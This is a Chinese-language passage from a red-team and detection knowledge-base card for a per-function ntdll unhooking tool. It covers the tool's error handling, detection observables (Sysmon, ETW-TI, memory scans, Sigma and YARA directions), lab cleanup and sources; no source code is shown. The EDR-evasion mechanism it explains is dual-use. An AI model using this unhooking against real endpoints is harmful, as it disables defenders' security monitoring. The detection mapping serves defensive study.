| 导出项为转发字符串（RVA 在导出目录内）或非可执行节 RVA | 分别计入 `forwarder_skipped` / `noncode_skipped`，不参与函数长度计算与字节恢复；序号导出（无名字项）亦不进入按名集合 | 不单独失败 | 计入 `--selftest` 输出的 `forwarder_skipped`/`noncode_skipped` |
| `<FUNCTION_LIST>` 格式非法 / 名字不在干净非转发代码导出中 | 格式非法（空项、连字符、超长等）在合并阶段拒绝；名字格式合法但导出表无此项（或仅是转发导出/序号导出）在区间选择阶段拒绝，均不写字节 | 1 或 3 | `E_ARG`（格式）或 `E_VERIFY`（名字不存在） |
| 目标 EAT 被改：同名导出目标 RVA ≠ 干净 RVA 或名字缺失 | `--selftest` 报告 `eat_mismatch`/`missing_exports` 只读退出 0；正式恢复在写回前拒绝，避免按错误 RVA 改无关代码 | 0（仅自检）或 3 | 自检 `E_OK`；正式 `E_VERIFY`（`fatal`） |
| 跨进程 `target_pid` 未带 `--allow-cross-process` / PID 未运行 / 权限不足 | 未带确认开关在合并阶段拒绝；`OpenProcess` 遇到 PID 不存在归 `E_NOT_FOUND`，PPL 或权限拒绝归 `E_PERM` | 1 或 4 | `E_ARG` / `E_NOT_FOUND` / `E_PERM`（`fatal`） |
| 跨进程目标为 WOW64/32 位、非 x64 PE 或版本不同 | `IsWow64Process` 或 PE `Machine=0x8664`/`Magic=0x20B` 检查拒绝；跨 build `peLayoutMatches` 拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 目标函数所在页为 `PAGE_GUARD`、`PAGE_NOACCESS`、未提交或非 `MEM_IMAGE` | `scanDirty`/`isRangeReadable` 或页校验在改保护前拒绝，不触发 guard 异常、不摘除 guard | 3（或读失败 2/4） | `E_VERIFY`（权限类为 `E_PERM`） |
| ACG（`ProhibitDynamicCode`）或 EDR 内核回调阻断 `VirtualProtect(Ex)` 改 RWX | 阶段 A 改保护失败：已改页立即恢复基线保护，原字节尚未写入，按 Win32 错误码退出 | 4（访问被拒）或 2 | `E_PERM` / `E_INTERNAL`（`fatal`） |
| 阶段 B 写入中途失败（如远端页被外部释放/改权） | 页仍保持可写时逆序写回已写函数的 `before` 备份，并恢复所有已改页原保护后抛错 | 2 或 4 | `E_INTERNAL` 或 `E_PERM`（`fatal`） |
| 阶段 C 页保护还原或 `FlushInstructionCache` 失败 | 已恢复干净字节保留不回滚；保护还原每项重试一次并记 `protect.restore_failed` WARN，随后报错退出 | 2 或 4 | `E_INTERNAL`/`E_PERM` + `protect.restore_failed` |
| 配置文件与 JSON 错误 | 默认 `./cskf.json` 缺失跳过 JSON 层；显式缺失/为目录、读取拒绝、JSON 语法/BOM/UTF-8/重复键/非对象/超 1 MiB、字段类型不符分别归类 | 1、4、3 | `E_ARG`、`E_PERM`、`E_JSON`、`E_VERIFY`（`fatal`） |

离线自检中 `specs[2].len == 96` 的来源是：合成第一节 `[0x1000, 0x1080)` 中最后一个导出 RVA 为 `0x1020`，下一个导出 `0x2000` 已在第二节，右端被截断到本节节尾 `0x1080`，长度 `0x1080 - 0x1020 = 96`；这验证了「按下一个导出地址截断」不会跨节吞入空隙。`NtStub`/`ZwStub` 同址别名测试验证选 `ZwStub,NtStub` 只返回 1 个区间，避免同一段代码重复改保护、重复写回。

## 对应检测观测

以下观测点按本卡实际调用链整理，并回填链接到库内 [用户态钩子与解除：检测映射](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/检测映射.md)（第 1–6 节）与 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md)（第 5.5、5.6、6.2、6.4、8.1 节）。本卡只做文档核对，**未开启 ETW-TI、未配置 Sysmon、未对任何进程做挂钩或去钩实测**；事件 ID 与字段名以目标 Windows build 的 manifest/provider 实际定义为准，库内专属规则名与阈值**写卡时回填**。

- **ntdll `.text` 与磁盘/KnownDlls 恢复一致（钩子被抹除）**：扫描方按 [pe-sieve 拆解注释](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/拆解注释/pe-sieve-内存代码比对与钩子识别.md) 与 [检测映射](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/检测映射.md) 第 3 节判据，把进程内 `ntdll` 可执行节与按目标基址重定位后的磁盘/干净副本比对（需排除 IAT thunk、代码节内导出表项、CFG `GuardCFCheckFunctionPointer` 等加载器写定字段）。本卡成功恢复并去钩后，所选函数区间的字节差异消失：去钩后单次快照显示 `ntdll` 入口为原始桩字节（如 `4C 8B D1 B8 ...`），跳转目标回到 `ntdll` 内而非外部替身/私有页。要点与边界：① 快照必须在**挂钩后、去钩前**采集才能看到被抹除的差异区间，去钩后的「无差异」不能反推「从未被挂钩」；② 只有 `<FUNCTION_LIST>` 为 `"*"` 且差异仅位于非转发导出代码区间时，所选恢复区间并集才覆盖全部非转发导出代码；EAT 项（RVA 被改）本卡拒绝写，非导出内部代码、`kernelbase`/`kernel32` 层钩子不改；③ `PAGE_GUARD`、VEH、调试寄存器 `Dr0–Dr7` 硬件断点不改字节，脱钩恢复对它们无效（需检查异常处理链与线程上下文）；④ 本卡不覆盖导出入口之前的 `patchAbove` 热补丁式跳转区。Sysmon/安全日志**没有**「`.text` 被改写或恢复」事件，内存扫描报告需单独入库并与时间线对齐。
- **EDR 模块完整性校验告警与重装拉锯**：安全产品自检线程会周期读取自己钩住函数的入口/跳板与目标地址；本卡把补丁字节写回干净值后，产品可观测到「补丁字节不等于预期补丁 / 跳板仍存活但入口不再指向替身」，从而触发模块完整性告警、写日志、上报云端或终止受保护进程（具体行为因产品而异，本卡未实测具体产品）。若产品立即或定时重挂钩，本程序第 2 轮起的复扫会看到差异重现并输出 `verify.rehook` WARN（`rehook_detections` 增长）；防守方在 EDR 日志侧应同时看到「用户态钩子消失/被篡改」告警与重挂钩动作。另一强信号是**双重观测断流差**：内核回调、ETW-TI 或 `kernelbase` 层仍记录某进程的内存分配/句柄/线程活动，而依赖 `ntdll` 入口钩子的用户态遥测在恢复后突然不再上报对应参数级事件——对照 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md) 第 5.3、5.5、6.4 节。去钩本身不关闭内核回调、ETW-TI 或驱动过滤，也不改变 AMSI/脚本层扫描（AMSI 仅在脚本/.NET 内容进入 `amsi.dll` 时相关）。
- **恢复期间页保护翻转（`RX → RWX → RX`）与写时复制**：本卡把差异函数涉及的 `.text` 页从原始保护（通常 `PAGE_EXECUTE_READ` `0x20`）改为 `PAGE_EXECUTE_READWRITE`（`0x40`），写回后逐页还原。观测点：① ETW-TI（`Microsoft-Windows-Threat-Intelligence`，消费端通常需反恶意软件/ELAM 级权限）中 `NtProtectVirtualMemory`/`ProtectVirtualMemory` 类事件的目标地址落在已加载 `ntdll` 代码页、新保护含写+执行，可关注 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect`（字段随 build）与用户态调用栈/RIP——栈顶返回地址落在本程序 EXE 而非 `kernelbase`/`ntdll` 常规包装内；② 连续 `VirtualQuery`/`VirtualQueryEx` 采样（毫秒级间隔）可捕捉到短暂 RWX 或还原后的页保护值变化，但快速窗口可能漏采；③ 写时复制使原本跨进程共享的 `MEM_IMAGE` 代码页被改写为**进程私有物理页**（页帧不再与其他进程共享，VAD 类型仍常为 `MEM_IMAGE`，私有内存页统计/页哈希按进程内映射读取时与其他进程同 RVA 页不同）；④ 所有保护在阶段 C 恢复，若阶段 C 失败则留下异常的 `RWX` 代码页并可由 `VirtualQuery` 扫到（对应库内「`.text` 出现可写属性」判据）。Sysmon 标准事件没有通用页保护翻转事件。
- **干净副本映射与磁盘回读的旁路痕迹**：KnownDlls 路径在本进程打开 `\KnownDlls\ntdll.dll` 节对象并映射 `SEC_IMAGE` 视图：该视图**不在 PEB `InLoadOrderModuleList` 模块列表**里（因此通常不产生新的 Sysmon EID 7 `ImageLoad`），但用 `VirtualQuery` 遍历 VAD、对比「VAD 有而 PEB 模块列表没有」的映像映射，或查找路径/映射来源异常的 `ntdll` 视图可发现额外干净副本；程序结束时视图被 `NtUnmapViewOfSection` 卸载，痕迹只存在于运行窗口内。`\KnownDlls` 句柄操作可结合对象访问审计或内核对象遥测（若配置）观察。System32 文件路径（显式 `file` 或 `auto` 回退）会对 `%SystemRoot%\System32\ntdll.dll` 产生 `CreateFileW` 与映射读取：ETW `Microsoft-Windows-Kernel-File`（Read/Create 类事件，字段含文件路径/进程 ID）与 minifilter 文件过滤可见；对已运行进程而言「进程运行途中再次从磁盘读取自己的 `ntdll.dll`」是值得与进程启动基线对比的行为。映射与文件本身的库内参考见 [MapViewOfFile 归档文档](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-sdk-api-memory/sdk-api-src/content/memoryapi/nf-memoryapi-mapviewoffile.md) 与 [VirtualProtect 归档文档](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-sdk-api-memory/sdk-api-src/content/memoryapi/nf-memoryapi-virtualprotect.md)。
- **Sysmon 与 Windows 安全日志**：直接运行本卡 EXE 会产生 Sysmon EID 1 `ProcessCreate`（字段 `Image`、`CommandLine`、`ParentImage`、`Hashes`、`User`；命令行里可见 `--clean-source`、`--function-list`、`--target-pid`、`--allow-cross-process` 等特征参数）与 Windows 安全日志 4688（需开启审核进程创建并启用命令行记录，退出对应 4689）。本进程模式（`target_pid=0`）**不产生** Sysmon EID 10 `ProcessAccess` 与 EID 8 `CreateRemoteThread`（本卡从不调用 `CreateRemoteThread`），EID 7 通常也不因映射 KnownDlls 或读写自身内存而出现。跨进程模式（外部 `<TARGET_PID>`）在 `OpenProcess` 时产生 EID 10：重点字段 `SourceImage`（本卡 EXE）、`TargetImage`（靶进程）、`GrantedAccess`（只读自检 `0x410` = `PROCESS_QUERY_INFORMATION 0x400` + `PROCESS_VM_READ 0x10`；恢复 `0x438` 另含 `PROCESS_VM_OPERATION 0x8` + `PROCESS_VM_WRITE 0x20`）、`CallTrace`（模块+偏移调用栈，是否出现随 Sysmon 版本/配置），以及打开/读写内存的 ETW-TI 事件。Sysmon 配置若排除了进程对自身句柄访问，本进程行为在 EID 10 上天然不可见；采集配置与字段核对见 [Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Windows 审计证据](../../../../检测响应/Windows审计证据/README.md)。
- **规则方向、误报与 ATT&CK 回填**：Sigma 周边方向可关联 Sysmon 1/4688 命令行（`ntdll`/`unhook`/`脱钩` 参数与 `--allow-cross-process`）、Sysmon 10 对高价值目标（含自建靶服务）的 `GrantedAccess` 含 `0x20`/`0x8` 的来源非系统进程，以及「短期内同一进程对 `ntdll.dll` 文件重复回读 + 自身代码页改保护」；YARA 内存规则可匹配 `ntdll` 导出桩入口被 `E9`/`FF 25`/`EB` 覆盖（去钩前快照有效）与私有可执行内存中的跳板，规则语法与库内示例见 [Sigma 规则](../../../../检测响应/Sigma规则/README.md) 与 [YARA 文件规则](../../../../检测响应/YARA文件规则/README.md)。主要误报来源：合法 EDR/反作弊/性能分析工具自身钩子与周期重挂钩、调试器附加写 `int3` 断点后恢复、OS 热补丁（Windows hotpatch 映像）、Windows 更新后磁盘 `ntdll.dll` 与已加载版本不同（已由本卡 `peLayoutMatches` 拦截）。网络侧 Suricata/Zeek 看不到脱钩本身，只用于把后续外联行为关联回同一进程。
- **ATT&CK 与库内检测映射回填**：主技术编号为 **`T1562.001` Impair Defenses: Disable or Modify Tools**（<https://attack.mitre.org/techniques/T1562.001/>）：在攻击者语境下逐函数恢复被 EDR 挂钩的 `ntdll` 导出属于修改/削弱防御工具的用户态检测能力；跨进程恢复授权靶场进程时还涉及 `T1055` Process Injection（<https://attack.mitre.org/techniques/T1055/>，跨进程写内存语境补充）。防守方完整性审计角度应同时把「安全产品的自有 `ntdll` 钩子被抹除」作为防御完整性事件对待。本卡已将 ATT&CK 编号回填并链接库内已有的 [用户态钩子与解除/检测映射.md](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/检测映射.md)（第 1–3 节观测字段与判据、第 5 节盲区与误报、第 6 节隔离验证方法）；该映射页目前未单列 R-C2X-203 专属条目，R-C2X-D16 汇总映射 `检测映射-主机与内存.md` 尚未入库，故**本卡专属规则名、阈值与 D16 汇总条目写卡时回填**，不编造未存在的文件链接。隔离靶场验证步骤可直接按检测映射第 6 节设计执行（快照固定基线 → 挂钩后去钩前内存扫描 → 去钩后复扫 → 全程 ETW-TI/Sysmon/ETW Kernel-File 时间线合并 → 字段核对）。

## 清理与回滚

本卡不修改磁盘 `ntdll.dll`、不写注册表/服务/计划任务，也不创建持久文件。需要回滚的是**进程内存中的代码字节、页保护以及实验期间安全产品钩子状态的变化**：

- **程序内自动回滚（异常/失败路径）**：`restoreDirty` 在改保护前已把每个差异函数的原字节 `before` 保存在内存 `DirtyItem` 中；改保护中途失败只把已改页恢复为各自 `origProtect`，不触碰字节；写入中途失败在页仍可写时按逆序写回已写函数的 `before` 字节并恢复全部已改页保护；保护还原阶段对失败页自动重试一次并记 WARN。`CleanView` 与 `Target` 析构负责卸载干净视图、关闭节/文件/映射句柄以及跨进程 `OpenProcess` 句柄（本进程伪句柄不关闭）。
- **恢复后状态如何回到实验前（关键）**：一旦正式恢复成功，目标函数中的用户态钩子字节已被干净字节覆盖——这包括合法 EDR 的钩子，也包括靶场自建注入器安装的钩子。程序本身**不提供把钩子写回去的反向功能**（清理时不应把未知旧钩子当基线写回）。在隔离靶场恢复实验前状态的正确做法是：
  1. 若实验目标是由自建测试程序自行注入并挂钩的，结束自建靶进程并重新运行启动链，让测试注入器按原流程重新挂钩；或直接重启靶场进程（操作系统加载器会映射干净 `ntdll`，随后由授权测试注入器/安全代理按启动流程重新建立钩子）。
  2. 若靶场装有安全测试产品且去钩实验影响了其自检状态，按产品在隔离测试环境中的标准恢复流程处理，或直接**回滚测试虚拟机快照**到实验前基线，确保产品驱动、服务与用户态传感器一致恢复。
  3. 若进程在写入窗口被强制终止（任务管理器结束/断电），改动只留在该进程私有页中，进程退出即随地址空间销毁而消失；重新启动靶进程即可得到干净的初始映像，磁盘文件从未被改动。
- **清理临时文件与编译产物**：在临时构建目录删除 `ntdll逐函数脱钩恢复.exe`、`ntdll逐函数脱钩恢复.obj`、临时 `cskf.json`、重定向日志（如 `verify.jsonl`）；核对目录中没有把任何二进制、`.jsonl` 或配置副本提交进仓库（仓库只保留本卡 Markdown）。
- **清除临时环境变量**：当前测试 shell 若设置过 `CSKF_CONFIG`、`CSKF_FUNCTION_LIST`、`CSKF_CLEAN_SOURCE`、`CSKF_TARGET_PID`、`CSKF_LOG_LEVEL`，用 PowerShell `Remove-Item Env:CSKF_CONFIG, Env:CSKF_FUNCTION_LIST, Env:CSKF_CLEAN_SOURCE, Env:CSKF_TARGET_PID, Env:CSKF_LOG_LEVEL -ErrorAction SilentlyContinue`（或 Bash `unset CSKF_CONFIG CSKF_FUNCTION_LIST CSKF_CLEAN_SOURCE CSKF_TARGET_PID CSKF_LOG_LEVEL`）清除，并核对 `Get-ChildItem Env:CSKF_*` 无本卡残留。
- **遥测配置回滚与复验**：若为了观测临时启用了 ETW 会话（例如自建的 ETW-TI/Kernel-File 采集会话）或临时修改过 Sysmon 配置，只停止**自己创建的**会话名（如 `logman stop <自建会话名> -ets`）并删除对应临时 `.etl`/导出的 `.evtx` 副本；Sysmon 用测试前备份的配置文件恢复（`sysmon -c <备份配置文件>`，仅限隔离测试虚拟机，不在宿主机做全局改动），核对 Sysmon 配置与测试前哈希一致。
- **复验清单**：① 重跑 `ntdll逐函数脱钩恢复.exe --selftest`，确认 `writes=0` 且配置/版本校验通过；② 用 `VirtualQuery` 或内存扫描确认被测 `ntdll` 页保护均为正常可执行保护（无残留 `PAGE_EXECUTE_READWRITE`）、模块列表无额外残留；③ 检查靶场进程（若是本进程模式则已退出）与自建 ETW 会话均已按预期停止或回滚；④ 检查临时环境变量、临时 `.exe`/`.obj`/`.json`/`.jsonl` 均已清理，虚拟机快照已回滚到干净基线。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡字段、代码单元分段与收尾四节约定）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层合并、JSON Lines 字段、退出码 0–4 与错误短码、注释与 200 行分段上限）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-203 清单行原文与完成标准）。
- [用户态钩子与解除：机制与源码拆解](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/机制与源码拆解.md)（第 3.3 节转发导出、第 3.5 节 `PAGE_GUARD`、第 5.1–5.6 节检测判据与去钩痕迹、第 6.1–6.4 节按文件恢复与 KnownDlls 干净视图语义、第 8.1–8.2 节常见误解与未验证项）、[检测映射](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/检测映射.md)（第 1–6 节观测层次、字段、判据与盲区）、[专题 README](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/README.md)。
- [UnhookMe 拆解注释](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/拆解注释/UnhookMe-动态解析与按文件去钩.md)（导出解析、转发跳过、前 32 字节比对的局限）、[pe-sieve 拆解注释](../../../../检测响应/终端检测机制深挖/用户态钩子与解除/拆解注释/pe-sieve-内存代码比对与钩子识别.md)（重定位后干净副本比对与合法差异排除）、[直接与间接系统调用](../../../../检测响应/终端检测机制深挖/直接与间接系统调用/README.md)（`Nt*` 桩与 syscall 指令位置关系）。
- [来源说明：用户态钩子与解除](../../../../参考资料/来源说明/红队与对抗/用户态钩子与解除.md)（UnhookMe MIT、pe-sieve BSD-2-Clause 等上游固定提交与许可、未执行声明）；[来源说明：内存取证与痕迹](../../../../参考资料/来源说明/红队与对抗/内存取证与痕迹.md)（MicrosoftDocs sdk-api/win32 内存文档固定提交 `656e9656bfaef34dd29cd7ee9e1146aec17e924c` / `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583` 与 CC BY 4.0 许可）。
- 库内相邻参考卡与目录：[MapViewOfFile 归档原文](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-sdk-api-memory/sdk-api-src/content/memoryapi/nf-memoryapi-mapviewoffile.md)、[VirtualProtect 归档原文](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-sdk-api-memory/sdk-api-src/content/memoryapi/nf-memoryapi-virtualprotect.md)、[VirtualProtectEx 归档原文](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-sdk-api-memory/sdk-api-src/content/memoryapi/nf-memoryapi-virtualprotectex.md)、[内存保护常量](../../../../检测响应/内存与执行环境/内存取证与痕迹/上游原文/microsoft-win32-memory/desktop-src/Memory/memory-protection-constants.md)；同目录 [x64内联钩子引擎.md](x64内联钩子引擎.md)（R-C2X-200，对照多线程挂起、CFG/CET 与页保护写回）、[ntdll重映射解除钩子.md](../../../../检测响应/免杀与终端规避/代码卡/规避/hook/ntdll重映射解除钩子.md)（R-C2X-35，对照整节 `.text` 覆盖与本卡按函数粒度差异及 KnownDlls 打开权限）、[代码卡 README](../README.md)、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)。

### 官方文档与标准

以下 URL 为官方文档定位，核对依据为库内已归档原文与库内机制拆解/已交付卡核对记录；本次写卡未重新在线抓取网页（本地归档取得日期 2026-12-20，本卡整理日期 2026-12-23）。

| 标题 | 发布者 | 原始地址 | 版本 / 核对依据 | 许可 |
| --- | --- | --- | --- | --- |
| MapViewOfFile function (memoryapi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-mapviewoffile> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`，文档 `ms.date 10/30/2024`；`dwFileOffsetHigh/Low` 与 `SEC_IMAGE` 映射差异 | 文档 CC BY 4.0 |
| VirtualProtect function (memoryapi.h) / VirtualProtectEx | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | 同上 commit；VirtualProtect `ms.date 02/05/2024`；按页粒度改保护与 `oldProtect` 语义 | 文档 CC BY 4.0 |
| Memory Protection Constants | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`；`PAGE_EXECUTE_READ`(0x20)、`PAGE_EXECUTE_READWRITE`(0x40)、`PAGE_GUARD` 保护常量 | 文档 CC BY 4.0 |
| PE format / IMAGE_EXPORT_DIRECTORY / Base relocations | Microsoft Learn | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | PE32+ 可选头（Magic 0x20B）、导出目录 `AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions`、转发导出与 `.reloc` `DIR64` 结构（按 SDK `winnt.h` 头布局核对） | 文档 CC BY 4.0 |
| NtOpenSection / NtMapViewOfSection / NtUnmapViewOfSection | Microsoft Learn（库内机制整理交叉核对） | <https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntopensection> ；<https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntmapviewofsection> | 本专题库内文档未归档这两页原文；签名与 `SECTION_MAP_READ`/`ViewUnmap`/`PAGE_READONLY` 参数按库内机制拆解 6.2 节及已交付 R-C2X-35 核对记录整理，具体返回值以目标 Windows build 原生头/系统行为为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际编译版本以本地 `cl` 输出为准） | 官方页面各自条款 |
| MITRE ATT&CK：T1562.001 Impair Defenses: Disable or Modify Tools；T1055 Process Injection | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562.001/> ；<https://attack.mitre.org/techniques/T1055/> | 页面版本以官方站点为准；编号与名称仅作出处标注 | CC BY-SA 4.0 |

### 许可

本卡正文与所附 C++17 源码均为项目原创内容，采用 MIT 许可（项目补写）。机制设计参考了库内 `UnhookMe`（MIT，固定提交 `ff8dc75967381e6bdfb6820cca564ee5250cce58`）与 `pe-sieve`（BSD-2-Clause，固定提交 `7517ed395b2cc26cff8069f2b819417aaf8d5d11`）的拆解说明，但**未复制上游源码**到本卡代码中；引用到的库内微软文档摘页为 CC BY 4.0，本卡未修改其原文。Microsoft、Windows、Sysmon、ETW 等名称与 MITRE ATT&CK 编号归各自权利人所有，仅作出处与事实说明。示例配置只含本机当前进程、KnownDlls/System32 语义与虚构时间戳/计数，不含真实域名、公网 IP、令牌、凭据、密钥或主机信息。

取得日期：2026-12-23。

